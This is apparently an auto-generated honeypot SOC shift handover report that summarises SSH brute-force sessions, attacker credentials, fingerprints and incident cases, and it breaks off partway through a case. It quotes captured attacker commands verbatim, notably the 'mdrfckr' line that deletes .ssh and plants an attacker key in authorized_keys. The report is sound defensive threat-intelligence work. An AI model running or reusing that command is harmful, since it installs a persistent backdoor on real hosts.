# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2026-12-18 |
| **Generated At** | 2026-12-18T03:05:39Z |
| **Shift Time** | 03:05 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **86** |
| Confirmed Threats | **70** |
| False Positives Filtered | **16** (18.6%) |
| Unique Attacker IPs | **57** |
| Countries of Origin | **24** |
| High Severity Cases | **49** |
| Medium Severity Cases | **0** |
| Low Severity Cases | **37** |
| Malware Samples Analyzed | **9** HIGH · **26** MED · 0 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **70** |
| Unique Credential Pairs | **58** |
| Unique Usernames | **7** |
| Unique Passwords | **56** |
| Successful Auth Pairs | **63** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `root` | 50 |
| `pi` | 6 |
| `test` | 4 |
| `google` | 3 |
| `admin` | 3 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `admin` | 5 |
| `starfish` | 4 |
| `test` | 4 |
| `google` | 3 |
| `abcd1234` | 2 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `pi` | `starfish` | 4 |
| `test` | `test` | 4 |
| `google` | `google` | 3 |
| `admin` | `admin` | 2 |
| `Admin` | `admin` | 2 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `pi` | `starfish` | `121.167.171.219` | 2026-12-18T00:05:00 |
| `test` | `test` | `10.0.0.73` | 2026-12-18T00:07:20 |
| `test` | `test` | `138.226.239.233` | 2026-12-18T00:07:26 |
| `google` | `google` | `10.0.0.73` | 2026-12-18T00:07:40 |
| `admin` | `admin` | `77.90.185.29` | 2026-12-18T00:08:01 |
| `Admin` | `admin` | `94.125.103.130` | 2026-12-18T00:24:07 |
| `root` | `guest` | `10.0.0.73` | 2026-12-18T00:25:46 |
| `Admin` | `admin` | `10.0.0.73` | 2026-12-18T00:28:51 |
| `pi` | `abcd1234` | `10.0.0.73` | 2026-12-18T00:29:52 |
| `root` | `admin110` | `211.240.117.200` | 2026-12-18T00:38:25 |
| `root` | `1q2w3e5t!` | `202.1.27.61` | 2026-12-18T00:38:44 |
| `root` | `h4nGLhT4eYvO` | `202.1.27.61` | 2026-12-18T00:38:46 |
| `root` | `Admin@123.com` | `103.152.179.78` | 2026-12-18T00:39:45 |
| `root` | `CYj21C6r37C7` | `103.152.179.78` | 2026-12-18T00:39:47 |
| `root` | `qazxsw1234` | `61.76.38.54` | 2026-12-18T00:42:48 |
| `root` | `iX4JoG0CFokK` | `61.76.38.54` | 2026-12-18T00:42:49 |
| `root` | `a0147z` | `125.162.167.112` | 2026-12-18T00:44:04 |
| `root` | `hjbFIXCx7uyJ` | `125.162.167.112` | 2026-12-18T00:44:06 |
| `root` | `qazwsx1234!` | `152.32.204.201` | 2026-12-18T00:45:06 |
| `root` | `yvNJQtNWhTaR` | `152.32.204.201` | 2026-12-18T00:45:07 |
_… 43 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **86** |
| Sessions with Fingerprint | **14** |
| Unique HASSH Fingerprints | **14** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| Go SSH scanner | 36 |
| OpenSSH | 10 |
| libssh | 5 |
| Unknown | 4 |
| Perl Net::SSH | 2 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `2ec37a7cc8da...` | Mirai/variant | 25 | 1 |
| `f02b0c462905...` | libssh-based | 10 | 10 |
| `7d01d047ace6...` | Mirai/variant | 4 | 3 |
| `16443846184e...` | Generic scanner | 4 | 4 |
| `14b2ddda386a...` | Mirai/variant | 2 | 1 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `2ec37a7cc8da...` | Go SSH scanner | 25 | 1 | Mirai/variant |
| `f02b0c462905...` | OpenSSH | 10 | 10 | libssh-based |
| `7d01d047ace6...` | Go SSH scanner | 4 | 3 | Mirai/variant |
| `16443846184e...` | Go SSH scanner | 4 | 4 | Generic scanner |
| `95420f9d932d...` | Unknown | 3 | 3 | — |
| `14b2ddda386a...` | libssh | 2 | 1 | Mirai/variant |
| `3c0eaacec19b...` | Perl Net::SSH | 2 | 2 | Mirai/variant |
| `03a80b21afa8...` | libssh | 2 | 2 | Modern SSH client |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **30** |
| Campaign Clusters | **2** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 1 | 1 | `T1021.004, T1078, T1082, T1592` |
| **Mirai/IoT Botnet** | 🔴 HIGH | 1 | 1 | `T1082, T1592, T1105, T1059.004` |

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
```
echo __SSHB_0__; cat /proc/loadavg; ec=$?; echo; echo __SSHE_0_${ec}__; echo __SSHB_1__; uptime; ec=$?; echo; echo __SSHE_1_${ec}__; echo __SSHB_2__; cat /proc/uptime; ec=$?; echo; echo __SSHE_2_${ec}__; echo __SSHB_3__; uname -a; ec=$?; echo; echo __SSHE_3_${ec}__; echo __SSHB_4__; uname -r; ec=$?; echo; echo __SSHE_4_${ec}__; echo __SSHB_5__; cat /proc/version; ec=$?; echo; echo __SSHE_5_${ec}__; echo __SSHB_6__; cat /proc/sys/kernel/osrelease; ec=$?; echo; echo __SSHE_6_${ec}__; echo __SSHB_7__; hostname
```
```
cat /proc/loadavg
```
```
uptime
```
Source IPs: `211.240.117.200`

**🔴 HIGH · Mirai/IoT Botnet**

> Mirai-family IoT botnet. Executes busybox payloads for DDoS bot recruitment.

Representative commands:
```
enable
```
```
system
```
```
shell
```
```
sh
```
```
cat /proc/mounts; /bin/busybox KVWJV
```
Source IPs: `91.106.253.199`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **57** |
| Unique ASNs | **33** |
| High-Risk ASNs | **24** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS0` |  | 13 | HIGH |
| `AS213412` | ONYPHE SAS | 5 | LOW |
| `AS135377` | UCLOUD INFORMATION TECHNOLOGY (HK) LIMITED | 3 | HIGH |
| `AS6939` | Hurricane Electric LLC | 3 | HIGH |
| `AS396982` | Google LLC | 2 | LOW |
| `AS37963` | Hangzhou Alibaba Advertising Co.,Ltd. | 2 | HIGH |
| `AS63949` | Akamai Connected Cloud | 2 | HIGH |
| `AS25369` | Hydra Communications Ltd | 2 | LOW |

---

---

## 🚨 Priority Cases — Immediate Attention (48)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-7c11859c59ed

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]233` |
| **First Seen** | 2026-12-18 00:07 |
| **Last Seen** | 2026-12-18 00:07 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 00:07:25` | `cowrie.session.connect` |
| `2026-12-18 00:07:25` | `cowrie.client.version` |
| `2026-12-18 00:07:25` | `cowrie.client.kex` |
| `2026-12-18 00:07:26` | `cowrie.login.success` |
| `2026-12-18 00:07:26` | `cowrie.direct-tcpip.request` |
| `2026-12-18 00:07:26` | `cowrie.direct-tcpip.ja4` |
| `2026-12-18 00:07:26` | `cowrie.direct-tcpip.data` |
| `2026-12-18 00:07:26` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]233` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]233` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-171446f75af3

| Field | Detail |
|---|---|
| **Source IP** | `77.90.185[.]29` |
| **First Seen** | 2026-12-18 00:08 |
| **Last Seen** | 2026-12-18 00:08 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 00:08:01` | `cowrie.session.connect` |
| `2026-12-18 00:08:01` | `cowrie.client.version` |
| `2026-12-18 00:08:01` | `cowrie.client.kex` |
| `2026-12-18 00:08:01` | `cowrie.login.success` |
| `2026-12-18 00:08:01` | `cowrie.direct-tcpip.request` |
| `2026-12-18 00:08:01` | `cowrie.direct-tcpip.ja4` |
| `2026-12-18 00:08:01` | `cowrie.direct-tcpip.data` |
| `2026-12-18 00:08:02` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.90.185[.]29` to AbuseIPDB if not already reported
- [ ] Block `77.90.185[.]29` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-031aff8b0610

| Field | Detail |
|---|---|
| **Source IP** | `94.125.103[.]130` |
| **First Seen** | 2026-12-18 00:24 |
| **Last Seen** | 2026-12-18 00:24 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 00:24:06` | `cowrie.session.connect` |
| `2026-12-18 00:24:06` | `cowrie.client.version` |
| `2026-12-18 00:24:06` | `cowrie.client.kex` |
| `2026-12-18 00:24:07` | `cowrie.login.success` |
| `2026-12-18 00:24:07` | `cowrie.direct-tcpip.request` |
| `2026-12-18 00:24:07` | `cowrie.direct-tcpip.ja4h` |
| `2026-12-18 00:24:07` | `cowrie.direct-tcpip.data` |
| `2026-12-18 00:24:07` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `94.125.103[.]130` to AbuseIPDB if not already reported
- [ ] Block `94.125.103[.]130` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-5a8f09fd8ce1

| Field | Detail |
|---|---|
| **Source IP** | `211.240.117[.]200` |
| **First Seen** | 2026-12-18 00:38 |
| **Last Seen** | 2026-12-18 00:38 |
| **Session Duration** | 25s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~, echo __SSHB_0__; cat /proc/loadavg; ec=$?; echo; echo __SSHE_0_${ec}__; echo __SSHB_1__; uptime; ec=$?; echo; echo __SSHE_1_${ec}__; echo __SSHB_2__; cat /proc/uptime; ec=$?; echo; echo __SSHE_2_${ec}__; echo __SSHB_3__; uname -a; ec=$?; echo; echo __SSHE_3_${ec}__; echo __SSHB_4__; uname -r; ec=$?; echo; echo __SSHE_4_${ec}__; echo __SSHB_5__; cat /proc/version; ec=$?; echo; echo __SSHE_5_${ec}__; echo __SSHB_6__; cat /proc/sys/kernel/osrelease; ec=$?; echo; echo __SSHE_6_${ec}__; echo __SSHB_7__; hostname, cat /proc/loadavg, uptime` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1083 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 00:38:23` | `cowrie.session.connect` |
| `2026-12-18 00:38:23` | `cowrie.client.version` |
| `2026-12-18 00:38:24` | `cowrie.client.kex` |
| `2026-12-18 00:38:25` | `cowrie.login.success` |
| `2026-12-18 00:38:26` | `cowrie.session.params` |
| `2026-12-18 00:38:26` | `cowrie.command.input` |
| `2026-12-18 00:38:26` | `cowrie.command.failed` |
| `2026-12-18 00:38:26` | `cowrie.log.closed` |
| `2026-12-18 00:38:27` | `cowrie.session.params` |
| `2026-12-18 00:38:27` | `cowrie.command.input` |
| `2026-12-18 00:38:27` | `cowrie.session.file_download` |
| `2026-12-18 00:38:27` | `cowrie.log.closed` |
| `2026-12-18 00:38:28` | `cowrie.session.params` |
| `2026-12-18 00:38:28` | `cowrie.command.input` |
| `2026-12-18 00:38:28` | `cowrie.log.closed` |
| … | _43 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `211.240.117[.]200` to AbuseIPDB if not already reported
- [ ] Block `211.240.117[.]200` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-110404987408

| Field | Detail |
|---|---|
| **Source IP** | `202.1.27[.]61` |
| **First Seen** | 2026-12-18 00:38 |
| **Last Seen** | 2026-12-18 00:38 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 00:38:42` | `cowrie.session.connect` |
| `2026-12-18 00:38:42` | `cowrie.client.version` |
| `2026-12-18 00:38:42` | `cowrie.client.kex` |
| `2026-12-18 00:38:44` | `cowrie.login.success` |
| `2026-12-18 00:38:47` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `202.1.27[.]61` to AbuseIPDB if not already reported
- [ ] Block `202.1.27[.]61` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-b8c74ca6e287

| Field | Detail |
|---|---|
| **Source IP** | `103.152.179[.]78` |
| **First Seen** | 2026-12-18 00:39 |
| **Last Seen** | 2026-12-18 00:39 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 00:39:44` | `cowrie.session.connect` |
| `2026-12-18 00:39:44` | `cowrie.client.version` |
| `2026-12-18 00:39:44` | `cowrie.client.kex` |
| `2026-12-18 00:39:45` | `cowrie.login.success` |
| `2026-12-18 00:39:47` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `103.152.179[.]78` to AbuseIPDB if not already reported
- [ ] Block `103.152.179[.]78` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-635810a679dd

| Field | Detail |
|---|---|
| **Source IP** | `61.76.38[.]54` |
| **First Seen** | 2026-12-18 00:42 |
| **Last Seen** | 2026-12-18 00:42 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 00:42:47` | `cowrie.session.connect` |
| `2026-12-18 00:42:47` | `cowrie.client.version` |
| `2026-12-18 00:42:47` | `cowrie.client.kex` |
| `2026-12-18 00:42:48` | `cowrie.login.success` |
| `2026-12-18 00:42:50` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `61.76.38[.]54` to AbuseIPDB if not already reported
- [ ] Block `61.76.38[.]54` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-abd62745478a

| Field | Detail |
|---|---|
| **Source IP** | `125.162.167[.]112` |
| **First Seen** | 2026-12-18 00:44 |
| **Last Seen** | 2026-12-18 00:44 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 00:44:03` | `cowrie.session.connect` |
| `2026-12-18 00:44:03` | `cowrie.client.version` |
| `2026-12-18 00:44:03` | `cowrie.client.kex` |
| `2026-12-18 00:44:04` | `cowrie.login.success` |
| `2026-12-18 00:44:06` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `125.162.167[.]112` to AbuseIPDB if not already reported
- [ ] Block `125.162.167[.]112` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-cfe509e87c16

| Field | Detail |
|---|---|
| **Source IP** | `152.32.204[.]201` |
| **First Seen** | 2026-12-18 00:45 |
| **Last Seen** | 2026-12-18 00:45 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 00:45:05` | `cowrie.session.connect` |
| `2026-12-18 00:45:05` | `cowrie.client.version` |
| `2026-12-18 00:45:05` | `cowrie.client.kex` |
| `2026-12-18 00:45:06` | `cowrie.login.success` |
| `2026-12-18 00:45:07` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `152.32.204[.]201` to AbuseIPDB if not already reported
- [ ] Block `152.32.204[.]201` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-fd0695c6217c

| Field | Detail |
|---|---|
| **Source IP** | `94.254.25[.]158` |
| **First Seen** | 2026-12-18 00:48 |
| **Last Seen** | 2026-12-18 00:48 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 00:48:08` | `cowrie.session.connect` |
| `2026-12-18 00:48:08` | `cowrie.client.version` |
| `2026-12-18 00:48:09` | `cowrie.client.kex` |
| `2026-12-18 00:48:09` | `cowrie.login.success` |
| `2026-12-18 00:48:10` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `94.254.25[.]158` to AbuseIPDB if not already reported
- [ ] Block `94.254.25[.]158` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-285d7f9d1a65

| Field | Detail |
|---|---|
| **Source IP** | `107.155.15[.]218` |
| **First Seen** | 2026-12-18 00:48 |
| **Last Seen** | 2026-12-18 00:48 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 00:48:19` | `cowrie.session.connect` |
| `2026-12-18 00:48:19` | `cowrie.client.version` |
| `2026-12-18 00:48:20` | `cowrie.client.kex` |
| `2026-12-18 00:48:20` | `cowrie.login.success` |
| `2026-12-18 00:48:22` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `107.155.15[.]218` to AbuseIPDB if not already reported
- [ ] Block `107.155.15[.]218` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-f4b503ff5893

| Field | Detail |
|---|---|
| **Source IP** | `91.106.253[.]199` |
| **First Seen** | 2026-12-18 00:57 |
| **Last Seen** | 2026-12-18 00:58 |
| **Session Duration** | 31s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `enable, system, shell, sh, cat /proc/mounts; /bin/busybox KVWJV` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1083 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 00:57:45` | `cowrie.session.connect` |
| `2026-12-18 00:57:45` | `cowrie.telnet.option` |
| `2026-12-18 00:57:46` | `cowrie.login.success` |
| `2026-12-18 00:57:46` | `cowrie.session.params` |
| `2026-12-18 00:57:46` | `cowrie.command.input` |
| `2026-12-18 00:57:46` | `cowrie.command.failed` |
| `2026-12-18 00:57:46` | `cowrie.command.input` |
| `2026-12-18 00:57:46` | `cowrie.command.failed` |
| `2026-12-18 00:57:46` | `cowrie.command.input` |
| `2026-12-18 00:57:46` | `cowrie.command.failed` |
| `2026-12-18 00:57:46` | `cowrie.command.input` |
| `2026-12-18 00:57:46` | `cowrie.command.input` |
| `2026-12-18 00:58:17` | `cowrie.log.closed` |
| `2026-12-18 00:58:17` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `91.106.253[.]199` to AbuseIPDB if not already reported
- [ ] Block `91.106.253[.]199` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-80e832af29e8

| Field | Detail |
|---|---|
| **Source IP** | `58.20.201[.]4` |
| **First Seen** | 2026-12-18 00:59 |
| **Last Seen** | 2026-12-18 01:04 |
| **Session Duration** | 301s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 00:59:02` | `cowrie.session.connect` |
| `2026-12-18 00:59:02` | `cowrie.client.version` |
| `2026-12-18 00:59:03` | `cowrie.client.kex` |
| `2026-12-18 00:59:03` | `cowrie.login.success` |
| `2026-12-18 01:04:03` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `58.20.201[.]4` to AbuseIPDB if not already reported
- [ ] Block `58.20.201[.]4` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e8cd911f259d

| Field | Detail |
|---|---|
| **Source IP** | `200.105.172[.]184` |
| **First Seen** | 2026-12-18 01:03 |
| **Last Seen** | 2026-12-18 01:03 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 01:03:18` | `cowrie.session.connect` |
| `2026-12-18 01:03:18` | `cowrie.client.version` |
| `2026-12-18 01:03:19` | `cowrie.client.kex` |
| `2026-12-18 01:03:19` | `cowrie.login.success` |
| `2026-12-18 01:03:20` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `200.105.172[.]184` to AbuseIPDB if not already reported
- [ ] Block `200.105.172[.]184` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-45821a5dd854

| Field | Detail |
|---|---|
| **Source IP** | `41.93.28[.]12` |
| **First Seen** | 2026-12-18 01:04 |
| **Last Seen** | 2026-12-18 01:04 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 01:04:07` | `cowrie.session.connect` |
| `2026-12-18 01:04:07` | `cowrie.client.version` |
| `2026-12-18 01:04:07` | `cowrie.client.kex` |
| `2026-12-18 01:04:08` | `cowrie.login.success` |
| `2026-12-18 01:04:10` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `41.93.28[.]12` to AbuseIPDB if not already reported
- [ ] Block `41.93.28[.]12` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-1f60ec7d6a96

| Field | Detail |
|---|---|
| **Source IP** | `119.96.157[.]188` |
| **First Seen** | 2026-12-18 01:05 |
| **Last Seen** | 2026-12-18 01:10 |
| **Session Duration** | 302s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh` |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 01:05:40` | `cowrie.session.connect` |
| `2026-12-18 01:05:41` | `cowrie.client.version` |
| `2026-12-18 01:05:41` | `cowrie.client.kex` |
| `2026-12-18 01:05:43` | `cowrie.login.success` |
| `2026-12-18 01:05:44` | `cowrie.session.params` |
| `2026-12-18 01:05:44` | `cowrie.command.input` |
| `2026-12-18 01:05:44` | `cowrie.command.failed` |
| `2026-12-18 01:10:43` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `119.96.157[.]188` to AbuseIPDB if not already reported
- [ ] Block `119.96.157[.]188` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-44c74606da23

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-18 01:40 |
| **Last Seen** | 2026-12-18 01:41 |
| **Session Duration** | 11s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_1c2cf6369b5d958a3adf2a59462a367c_small_control'"'"' '"'"'check_1c2cf6369b5d958a3adf2a59462a367c'"'"'', printf '\n%s|%s\n' 'check_1c2cf6369b5d958a3adf2a59462a367c_small_control' 'check_1c2cf6369b5d958a3adf2a59462a367c', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_1c2cf6369b5d958a3adf2a59462a367c_small_math'"'"' "$((234*598+35))"', (234*598+35, printf '\n%s|%s\n' 'check_1c2cf6369b5d958a3adf2a59462a367c_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-18 01:40:55` | `cowrie.session.connect` |
| `2026-12-18 01:40:56` | `cowrie.client.version` |
| `2026-12-18 01:40:56` | `cowrie.client.kex` |
| `2026-12-18 01:40:58` | `cowrie.login.success` |
| `2026-12-18 01:41:00` | `cowrie.client.size` |
| `2026-12-18 01:41:01` | `cowrie.session.params` |
| `2026-12-18 01:41:02` | `cowrie.command.input` |
| `2026-12-18 01:41:02` | `cowrie.command.input` |
| `2026-12-18 01:41:02` | `cowrie.command.input` |
| `2026-12-18 01:41:02` | `cowrie.command.input` |
| `2026-12-18 01:41:02` | `cowrie.command.input` |
| `2026-12-18 01:41:02` | `cowrie.command.input` |
| `2026-12-18 01:41:02` | `cowrie.command.input` |
| `2026-12-18 01:41:02` | `cowrie.command.input` |
| `2026-12-18 01:41:02` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]77` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]77` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-34fcbb467a0c

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]77` |
| **First Seen** | 2026-12-18 01:43 |
| **Last Seen** | 2026-12-18 01:43 |
| **Session Duration** | 10s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
